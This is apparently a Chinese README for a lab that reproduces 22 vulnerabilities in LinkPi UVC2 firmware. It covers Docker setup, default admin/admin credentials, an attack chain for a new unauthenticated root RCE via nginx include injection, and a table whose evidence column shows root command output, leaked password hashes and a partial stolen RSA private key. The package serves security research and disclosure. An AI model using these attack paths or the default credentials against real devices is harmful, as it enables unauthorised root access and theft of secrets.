# LinkPi UVC2 20260930 漏洞复现交付

LinkPi UVC2（HiSilicon SS524V100，ARM32 EABI5）固件 build 20260930 的可复现实验环境与漏洞复现交付。
本目录含 22 条漏洞的 PoC / PCAP / 报告与 `MANIFEST.json` 契约：20 条从 ENC4S 迁移核验（均 PASS），
1 条本轮新挖掘（`VULN-relay-devmode-nginxconf-rce`，PASS），另补录 1 条同架构既有条目
（`VULN-jsonrpc-null-deref-netmanager-dos`，PASS）。

## 环境（镜像）

- 镜像 tag：`linkpi-uvc2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
- 镜像 digest：`sha256:37f843b56b42c3fb6d0a7af0f2a8aadbc8c3d39522c2cb1f48b4d178d0dded91`
- 固件：`rootfs-uvc2-20260930.zip`（234,659,211 字节，sha256
  `4b87471838dbfabb3fe110121da93c09e67f09630673f18e54aba3f4280986c5`，来源
  `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-uvc2-20260930.zip`）；`rootfs.ext4` 为
  Android sparse ext4（sparse sha256 `a1d4012ab9fea5a5e3f5f2ac5d69a23cd0e917e6ffc5999fb3b7eefbc21b7338`；
  sparse→raw 后 1,048,576,000 字节 sha256 `8bea1af6e6010836c43f6123a09b91efed25f5065dd573a261049b1a1e2dbc4a`），
  `debugfs rdump` 解包。
- 镜像 = 厂商 rootfs 原样（`FROM scratch`）+ `qemu-arm-static` + arm64 静态 busybox（入口/healthcheck）。
- 启动方式：`docker run -itdP` 只发布 80/tcp（php-fpm 只听容器内 127.0.0.1:9000，未发布）。

### 导入与启动

```bash
# 镜像已在本地时（或 docker load -i <交付的 tar 文件> 之后）：
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'linkpi-uvc2:20260930$' | head -1)
docker run -itdP --name linkpi_uvc2_20260930 "$IMG"
PORT=$(docker port linkpi_uvc2_20260930 80/tcp | sed 's/.*://')   # -P 每次重新分配端口，用 docker port 现查
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/login.php"   # 期望 200
```

### 一键验证

`bash $KIT/scripts/verify-image.sh <image> --port 80 --path /login.php --expect-code 200 --expect-title LinkPi`
→ 末行 `VERIFY_IMAGE: PASS`。

## 默认凭据

- Web 管理后台：`admin` / `admin`（出厂 `link/config/passwd.json` 为 md5("admin")；见 `VULN-default-admin-creds`）。
- LPH 接口 Digest 硬编码 `admin:admin`（见 `VULN-lph-login-typejuggling-auth-bypass`）。

## 复现环境说明与已知现象

- 容器只起 vendor nginx 1.22.1（+ nginx-http-flv-module 1.2.4）与 php-fpm 8.0.28（`-R`，root）；
  其余 vendor daemon（NetManager / Monitor / app.sh 等）不随镜像启动，按各报告 §4 用 `docker exec` 拉起
  （等价于真机 `init.sh` / `app.sh` 的启动顺序）。
- 容器内 uid/gid 未还原（全部 root 运行，不影响）；设备内核/驱动/视频采集未启动。
- 宿主为 macOS 时 `preflight.sh` 的 `os` / `bash` 项必然 FAIL（脚本仍可用；构建目录内放了 GNU `timeout` shim）。
- 镜像未做任何厂商二进制或配置改动。
- 新挖掘条目 `VULN-relay-devmode-nginxconf-rce` 的复现需要 nginx 以进程名 `nginx` 运行（vendor
  `mk_nginx_dev.sh` 的 `procExists nginx` 判定；容器默认入口在 `qemu-arm-static` 下进程名为
  `qemu-arm-static`，reload 不生效）。复现脚本通过 `docker exec` 重启为宿主内核原生运行的 vendor nginx
  （不改任何厂商文件），详见该条报告 §4。
- 补录条目 `VULN-jsonrpc-null-deref-netmanager-dos` 需要先按该条报告 §4 用 `docker exec` 拉起
  vendor `/link/bin/NetManager`（`/RPC2` 反代 127.0.0.1:6002，`net` 对象已注册）。

## 安全声明

默认口令弱，22 条漏洞均可在未认证状态下远程触发（含多条 root RCE）。**严禁暴露到公网**，只在本机/隔离网使用。

## 边界与未做事项

- 本轮**未复现** CVE-2026-155911 / CVE-2026-155912（按要求，仅保留于 ENC1 交付）。
- UVC2 rootfs 与 ENC4S 20260930 的 rootfs 仅配置类文件不同（`link/config/{board,config,group,hardware}.json`、
  `link/config/default/*`、`link/config/fac`、`link/config/led/`、`link/script/developer/.git/{index,logs/HEAD}`），
  `/link/webflex`、`/link/shell`、`/link/bin`、`/usr/nginx`、`/usr/php` 逐字节一致；20 条 VULN 的根因原样存在；
  `config.json` 为 10 条通道（2 条 USB cam1/cam2 + 4 条 net + file/colorKey/image/mix，35349 字节）。
- 本轮新挖掘：`VULN-relay-devmode-nginxconf-rce`（PASS，CVSS 9.8）——
  `relay.php` 未认证 `Conf::updateDeveloperConf` 写 `/link/script/config/developer.json` 并执行
  `/link/script/shell/mk_nginx_dev.sh`；`current` 路径穿越指向攻击者经 `createStorageFolder`/`uploadStorage.php`
  控制的 `/root/usb/<dir>`，其 `project.json` 的 `nginx.includeFile` 注入 nginx `include`，生成 `script.conf`
  覆盖 `web.conf` 并 reload，注入的 location 用绝对 `SCRIPT_FILENAME` 走根权限 php-fpm（9000）执行上传 PHP。
- 本轮挖掘复核了 nginx/PHP/CGI/system 服务、Monitor、NetManager、relay、update、upload 等面，除上述新挖掘
  与补录条目外未确认新的可复现漏洞（未确认线索与排除理由见各报告边界节）。
- 未跑 NVD 扩展检索（本轮是多条迁移轮，不满足 WORKFLOW §8.1 的单 CVE 种子条件）。
- 未评估：设备内核/驱动层、USB UVC 采集管线、telnetd/ssh 交互面、其它固件版本。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| VULN-default-admin-creds | PASS | 108 | evidence/VULN-default-admin-creds.pcap | poc/VULN-default-admin-creds.py | REPORT-VULN-default-admin-creds.md | admin/admin session -> /dashboard.php 200, /sys.php 200 |
| VULN-jsonrpc-null-deref-dos | PASS | 66 | evidence/VULN-jsonrpc-null-deref-dos.pcap | poc/VULN-jsonrpc-null-deref-dos.py | REPORT-VULN-jsonrpc-null-deref-dos.md | baseline /RPC6 remote.getState -> HTTP 200; POST /RPC6 rpcz_02ad37d0.no_such_method -> HTTP 502; recheck /RPC6 remote.getState -> HTTP 502; /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| VULN-nginx-config-alias-disclosure | PASS | 164 | evidence/VULN-nginx-config-alias-disclosure.pcap | poc/VULN-nginx-config-alias-disclosure.py | REPORT-VULN-nginx-config-alias-disclosure.md | GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 35349 bytes; PHP-side client address is non-loopback (Local::get_net_state refused) |
| VULN-lph-login-typejuggling-auth-bypass | PASS | 120 | evidence/VULN-lph-login-typejuggling-auth-bypass.pcap | poc/VULN-lph-login-typejuggling-auth-bypass.py | REPORT-VULN-lph-login-typejuggling-auth-bypass.md | POST /link/User/lph_login passwd=true -> session PHPSESSID=...; get_ntpd -> '{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n  '; GET /config/LPHAUTH_RV_fa34007b95e79fda7982f13e_96debdad.txt -> 'LPHAUTH_RV_fa34007b95e79fda7982f13e_96debdad uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-monitor-api-auth-bypass-rce | PASS | 90 | evidence/VULN-monitor-api-auth-bypass-rce.pcap | poc/VULN-monitor-api-auth-bypass-rce.py | REPORT-VULN-monitor-api-auth-bypass-rce.md | GET /config/rce.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-ctx-cmdinj-multi | PASS | 86 | evidence/VULN-relay-ctx-cmdinj-multi.pcap | poc/VULN-relay-ctx-cmdinj-multi.py | REPORT-VULN-relay-ctx-cmdinj-multi.md | GET /config/net_8591eb6e.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-rtmpconf-execpull-rce | PASS | 110 | evidence/VULN-relay-rtmpconf-execpull-rce.pcap | poc/VULN-relay-rtmpconf-execpull-rce.py | REPORT-VULN-relay-rtmpconf-execpull-rce.md | GET /config/rtmp_5a1eceb1.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-saveconfigfile-filewrite-rce | PASS | 88 | evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap | poc/VULN-relay-saveconfigfile-filewrite-rce.py | REPORT-VULN-relay-saveconfigfile-filewrite-rce.md | GET /fwprobe_873ea804.php?c=id -> 'FWPROBE_RV-0d5ea6db187dde8921feee97_873ea804\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1; traversal /usb/fwprobe_trav_873ea804.txt -> 'FWPROBE_RV-0d5ea6db187dde8921feee97_873e' |
| VULN-relay-systemcrontab-cmd-injection | PASS | 86 | evidence/VULN-relay-systemcrontab-cmd-injection.pcap | poc/VULN-relay-systemcrontab-cmd-injection.py | REPORT-VULN-relay-systemcrontab-cmd-injection.md | GET /config/cron_d883b746.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-relay-updaterecordfilesname-traversal-rce | PASS | 102 | evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap | poc/VULN-relay-updaterecordfilesname-traversal-rce.py | REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md | GET /upr_6875a7e2/x.php?c=id -> 'UPREN_RV_094302ea149d42d5f3b7cabf_6875a7e2\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)'; client 192.168.65.1 |
| VULN-update-unsigned-tar-runonce-rce | PASS | 152 | evidence/VULN-update-unsigned-tar-runonce-rce.pcap | poc/VULN-update-unsigned-tar-runonce-rce.py | REPORT-VULN-update-unsigned-tar-runonce-rce.md | GET /config/upd_b32dbdfb.txt -> 'uid=0(root) gid=0(root) groups=0(root)\nnonce=RV-98e692c9e59f'; container-side source 192.168.65.1 |
| VULN-uploadconf-tzselect-rce | PASS | 76 | evidence/VULN-uploadconf-tzselect-rce.pcap | poc/VULN-uploadconf-tzselect-rce.py | REPORT-VULN-uploadconf-tzselect-rce.md | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-uploadres-traversal-rce | PASS | 50 | evidence/VULN-uploadres-traversal-rce.pcap | poc/VULN-uploadres-traversal-rce.py | REPORT-VULN-uploadres-traversal-rce.md | GET /lp_uploadres_probe.php -> 'VULNPROBE uid=0(root) gid=0(root) groups=0(root)\n REMOTE=192.168.65.1'; REMOTE_ADDR=192.168.65.1 |
| VULN-flvlive-null-deref-dos | PASS | 98 | evidence/VULN-flvlive-null-deref-dos.pcap | poc/VULN-flvlive-null-deref-dos.py | REPORT-VULN-flvlive-null-deref-dos.md | nginx-http-flv-module flv_live NULL-deref worker crash via GET /flv?port=1935&app=live HTTP/1.0 without Host; no-Host /flv trigger -> 0 bytes (eof=True); held keeper connection dropped (eof); dashboard 302 after trigger (worker respawned); repeat trigger identical (2nd keeper dropped) |
| VULN-flvlive-stream-leak-dos | PASS | 6024 | evidence/VULN-flvlive-stream-leak-dos.pcap | poc/VULN-flvlive-stream-leak-dos.py | REPORT-VULN-flvlive-stream-leak-dos.md | nginx-http-flv-module 1.2.4 /flv leaks one ngx_rtmp_live_stream_t per unique stream name (facb13cd fix absent): unique 200 -> <stream> 1->201; unique 200 -> <stream> 201->401; worker RSS 24992->25136 kB (+144 kB for 400 unique names) |
| VULN-netmanager-rpc-cmd-injection | PASS | 412 | evidence/VULN-netmanager-rpc-cmd-injection.pcap | poc/VULN-netmanager-rpc-cmd-injection.py | REPORT-VULN-netmanager-rpc-cmd-injection.md | GET /config/nm_2379a66a.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| VULN-appsh-onvif-gw-cmd-injection | PASS | 222 | evidence/VULN-appsh-onvif-gw-cmd-injection.pcap | poc/VULN-appsh-onvif-gw-cmd-injection.py | REPORT-VULN-appsh-onvif-gw-cmd-injection.md | GET /config/onv_d5544405.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| VULN-appsh-rtty-config-cmd-injection | PASS | 184 | evidence/VULN-appsh-rtty-config-cmd-injection.pcap | poc/VULN-appsh-rtty-config-cmd-injection.py | REPORT-VULN-appsh-rtty-config-cmd-injection.md | GET /config/rtty_6388aa9f.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| VULN-gpiosh-eval-hardware-cmd-injection | PASS | 122 | evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap | poc/VULN-gpiosh-eval-hardware-cmd-injection.py | REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md | GET /config/gpio_3ad58963.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| VULN-relay-renamestorage-oldname-traversal | PASS | 102 | evidence/VULN-relay-renamestorage-oldname-traversal.pcap | poc/VULN-relay-renamestorage-oldname-traversal.py | REPORT-VULN-relay-renamestorage-oldname-traversal.md | GET /files/rn_caa85fd1.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| VULN-relay-devmode-nginxconf-rce | PASS | 172 | evidence/VULN-relay-devmode-nginxconf-rce.pcap | poc/VULN-relay-devmode-nginxconf-rce.py | REPORT-VULN-relay-devmode-nginxconf-rce.md | GET /hook_7e2a3e5e.php -> 'DEVMODE_RV-af8744a8e126f844870e1a78\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| VULN-jsonrpc-null-deref-netmanager-dos | PASS | 80 | evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap | poc/VULN-jsonrpc-null-deref-netmanager-dos.py | REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_46c93ad0.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |

总计 22 条：PASS=22 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
